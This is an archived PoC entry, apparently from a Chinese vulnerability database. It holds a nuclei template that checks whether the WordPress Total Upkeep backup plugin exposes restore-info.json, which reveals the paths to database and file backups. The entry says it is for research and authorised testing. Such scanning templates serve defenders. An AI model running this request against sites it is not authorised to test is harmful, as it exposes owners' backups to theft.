---
title: 'wordpress-total-upkeep-backup-download: WordPress Total Upkeep Database and Files Backup Download'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: wordpress-total-upkeep-backup-download
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-total-upkeep-backup-download.yaml
biupoc_url: https://poc.biu.life/ti/s0M7jJFU8mbN3FVJ6CjfLiCiU6r5nhPsJm0P4f3kKwzRbKk-5FFHDxLe2Vg7dqS1d66VV8R_EAI36xk1FNHEhchMDintYwPSih4m2QwCS6LspEcSNL8wqNuePaSontk86crVT8kI
references:
- https://www.exploit-db.com/exploits/49252
- https://wordpress.org/plugins/boldgrid-backup/
- https://www.boldgrid.com/wordpress-backup-plugin/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-total-upkeep-backup-download.yaml
- https://www.boldgrid.com/support/total-upkeep/
- https://www.inmotionhosting.com/support/edu/wordpress/plugins/total-upkeep/
- https://help.dreamhost.com/hc/en-us/articles/360002133291-BoldGrid-Backup-Total-Upkeep
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/boldgrid-backup
- https://github.com/ping-0day/templates/blob/master/wordpress-total-upkeep-backup-download.yaml
---

# wordpress-total-upkeep-backup-download: WordPress Total Upkeep Database and Files Backup Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/s0M7jJFU8mbN3FVJ6CjfLiCiU6r5nhPsJm0P4f3kKwzRbKk-5FFHDxLe2Vg7dqS1d66VV8R_EAI36xk1FNHEhchMDintYwPSih4m2QwCS6LspEcSNL8wqNuePaSontk86crVT8kI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wordpress-total-upkeep-backup-download
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Exposed sensitive file in WordPress Total Upkeep wordpress plugin feature used.

## PoC

```yaml
id: wordpress-total-upkeep-backup-download

info:
  name: WordPress Total Upkeep Database and Files Backup Download
  author: princechaddha
  severity: high
  description: Exposed sensitive file in WordPress Total Upkeep wordpress plugin feature used.
  reference:
    - https://www.exploit-db.com/exploits/49252
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/boldgrid-backup/cron/restore-info.json"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "application/json"
        part: header

      - type: word
        words:
          - '"filepath"'
          - '/wp-content/boldgrid_backup_'
        condition: and
        part: body

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f15ea999e89b16ba17edde86ecf9a4bb9c1f1245d783364603dce5f014451a37022100d2cfd9c370dedeee943c0644f40cbf1b873b41fb8825cac2106d3b5de8b2980e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wordpress-total-upkeep-backup-download-wordpress-total-upkeep-database-and-files-backup-do.yaml`](../../pocs/2025/2025_wordpress-total-upkeep-backup-download-wordpress-total-upkeep-database-and-files-backup-do.yaml)


## 参考链接

- https://www.exploit-db.com/exploits/49252
- https://wordpress.org/plugins/boldgrid-backup/
- https://www.boldgrid.com/wordpress-backup-plugin/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wordpress-total-upkeep-backup-download.yaml
- https://www.boldgrid.com/support/total-upkeep/
- https://www.inmotionhosting.com/support/edu/wordpress/plugins/total-upkeep/
- https://help.dreamhost.com/hc/en-us/articles/360002133291-BoldGrid-Backup-Total-Upkeep
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/boldgrid-backup
- https://github.com/ping-0day/templates/blob/master/wordpress-total-upkeep-backup-download.yaml
